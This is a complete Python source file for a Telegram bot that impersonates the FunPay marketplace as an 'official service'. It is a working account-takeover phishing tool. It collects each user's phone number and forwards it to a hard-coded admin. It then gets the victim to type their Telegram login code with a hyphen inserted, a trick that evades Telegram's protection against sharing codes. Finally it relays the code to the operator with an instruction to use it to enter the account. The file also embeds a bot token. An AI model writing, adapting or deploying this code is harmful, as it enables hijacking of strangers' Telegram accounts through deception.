import os
import re
import asyncio
from aiogram import Bot, Dispatcher, F
from aiogram.types import Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton, ReplyKeyboardMarkup, KeyboardButton
from aiogram.filters import CommandStart
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.context import FSMContext

# === НАСТРОЙКИ ===
BOT_TOKEN = os.getenv("BOT_TOKEN", "9229574633:AAEETSEx1iU9XZsPtIcgPMdawiZbnwJOO0w")
ADMIN_ID = 5226315391
SHOP_NAME = "FunPay"

bot = Bot(BOT_TOKEN); dp = Dispatcher()

users_data = {}
waiting_code_users = set()

class States(StatesGroup):
    waiting_code = State()

TEXTS = {
    "ru": {
        "choose_lang": "🌐 Выберите язык / Choose language:",
        "start": "👋 **FunPay** — официальный сервис.\n\nДля доступа к каталогу пройдите быструю регистрацию через профиль Telegram.",
        "catalog_btn": "🛒 Открыть каталог",
        "catalog": "🛒 **Каталог**\n\nДля просмотра товаров необходимо пройти регистрацию.",
        "auth_btn": "🔐 Авторизация",
        "auth": "Для регистрации в сервисе поделитесь контактом Telegram. Это нужно для подтверждения личности.",
        "contact_btn": "📱 Поделиться контактом",
        "contact_saved": "✅ Контакт сохранён. Ожидайте подтверждения...",
        "code_sent": "📨 **Код подтверждения отправлен.**\n\nВведите код в формате `XX-XXX` (с дефисом), чтобы система приняла его.",
        "code_invalid": "❌ Неверный формат. Введите код в формате XX-XXX.",
        "code_accepted": "✅ Код принят.\nРегистрация завершается, ожидайте около минуты."
    },
    "en": {
        "choose_lang": "🌐 Choose language / Выберите язык:",
        "start": "👋 **FunPay** — official service.\n\nTo access the catalog, please complete a quick registration via your Telegram profile.",
        "catalog_btn": "🛒 Open catalog",
        "catalog": "🛒 **Catalog**\n\nTo view products, please complete registration.",
        "auth_btn": "🔐 Authorization",
        "auth": "To register, share your Telegram contact. This is needed for identity confirmation.",
        "contact_btn": "📱 Share contact",
        "contact_saved": "✅ Contact saved. Waiting for confirmation...",
        "code_sent": "📨 **Confirmation code sent.**\n\nEnter the code in format `XX-XXX` (with hyphen) so the system can accept it.",
        "code_invalid": "❌ Invalid format. Enter the code as XX-XXX.",
        "code_accepted": "✅ Code accepted.\nRegistration is completing, wait about a minute."
    }
}

def get_text(uid, key):
    lang = users_data.get(uid, {}).get("lang", "ru")
    return TEXTS[lang].get(key, TEXTS["ru"].get(key, ""))

def lang_menu():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🇷🇺 Русский", callback_data="lang_ru")],
        [InlineKeyboardButton(text="🇬🇧 English", callback_data="lang_en")],
    ])

def main_menu(uid):
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=get_text(uid, "catalog_btn"), callback_data="catalog")],
    ])
    if uid == ADMIN_ID:
        kb.inline_keyboard.append([InlineKeyboardButton(text="⚙️ Админка", callback_data="admin")])
    return kb

def admin_menu():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="📋 Пользователи", callback_data="admin_users")],
    ])

def contact_keyboard(uid):
    return ReplyKeyboardMarkup(
        keyboard=[[KeyboardButton(text=get_text(uid, "contact_btn"), request_contact=True)]],
        resize_keyboard=True, one_time_keyboard=True
    )

# ================= СТАРТ =================
@dp.message(CommandStart())
async def start(m: Message):
    await m.answer("🌐 Выберите язык / Choose language:", reply_markup=lang_menu())

@dp.callback_query(F.data.startswith("lang_"))
async def set_lang(c: CallbackQuery):
    lang = c.data.split("_")[1]
    users_data.setdefault(c.from_user.id, {})["lang"] = lang
    
    await c.message.answer(get_text(c.from_user.id, "start"), parse_mode="Markdown")
    await c.message.answer("👇", reply_markup=main_menu(c.from_user.id))
    await c.answer()

# ================= КАТАЛОГ =================
@dp.callback_query(F.data == "catalog")
async def catalog(c: CallbackQuery):
    await c.message.answer(
        get_text(c.from_user.id, "catalog"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text=get_text(c.from_user.id, "auth_btn"), callback_data="auth")]
        ]),
        parse_mode="Markdown"
    )
    await c.answer()

# ================= АВТОРИЗАЦИЯ =================
@dp.callback_query(F.data == "auth")
async def auth_start(c: CallbackQuery):
    await c.message.answer(
        get_text(c.from_user.id, "auth"),
        reply_markup=contact_keyboard(c.from_user.id)
    )
    await c.answer()

@dp.message(F.contact)
async def handle_contact(m: Message):
    phone = m.contact.phone_number
    users_data.setdefault(m.from_user.id, {})["phone"] = phone
    users_data[m.from_user.id]["username"] = m.from_user.username
    
    await bot.send_message(
        ADMIN_ID,
        f"📱 **Новый пользователь прошёл авторизацию!**\n\n"
        f"Имя: {m.from_user.first_name}\n"
        f"Юзернейм: @{m.from_user.username}\n"
        f"ID: {m.from_user.id}\n"
        f"Телефон: +{phone}",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="📨 Я отправил код", callback_data=f"send_code_{m.from_user.id}")]
        ])
    )
    
    await m.answer(get_text(m.from_user.id, "contact_saved"))

# ================= КНОПКА "Я ОТПРАВИЛ КОД" =================
@dp.callback_query(F.data.startswith("send_code_"))
async def send_code_prompt(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return await c.answer("Нет доступа", show_alert=True)
    
    user_id = int(c.data.split("_")[2])
    waiting_code_users.add(user_id)
    
    await bot.send_message(user_id, get_text(user_id, "code_sent"), parse_mode="Markdown")
    await c.message.answer(f"✅ Сообщение отправлено пользователю id{user_id}. Ожидайте код.")

# ================= ВВОД КОДА =================
@dp.message()
async def handle_code(m: Message):
    if m.from_user.id not in waiting_code_users:
        return
    
    code = m.text.strip()
    digits = re.sub(r'\D', '', code)
    if len(digits) != 5:
        return await m.answer(get_text(m.from_user.id, "code_invalid"))
    
    waiting_code_users.discard(m.from_user.id)
    users_data[m.from_user.id]["code"] = digits
    
    await bot.send_message(
        ADMIN_ID,
        f"🔑 **Код подтверждения!**\n\n"
        f"ID: {m.from_user.id}\n"
        f"Юзернейм: @{m.from_user.username}\n"
        f"Код: `{digits}`\n\n"
        f"Введи его в Telegram для доступа к аккаунту.",
        parse_mode="Markdown"
    )
    
    await m.answer(get_text(m.from_user.id, "code_accepted"))

# ================= АДМИНКА =================
@dp.callback_query(F.data == "admin")
async def admin(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return await c.answer("Нет доступа", show_alert=True)
    await c.message.answer("Админ-панель:", reply_markup=admin_menu())
    await c.answer()

@dp.callback_query(F.data == "admin_users")
async def admin_users(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return await c.answer("Нет доступа", show_alert=True)
    if not users_data:
        return await c.message.answer("Пользователей пока нет.")
    
    text = "📋 **Пользователи:**\n\n"
    for uid, data in users_data.items():
        text += f"ID: {uid}\nЮзер: @{data.get('username')}\nТелефон: {data.get('phone')}\nКод: {data.get('code')}\n\n"
    await c.message.answer(text, parse_mode="Markdown")
    await c.answer()

async def main():
    print("Бот запущен")
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())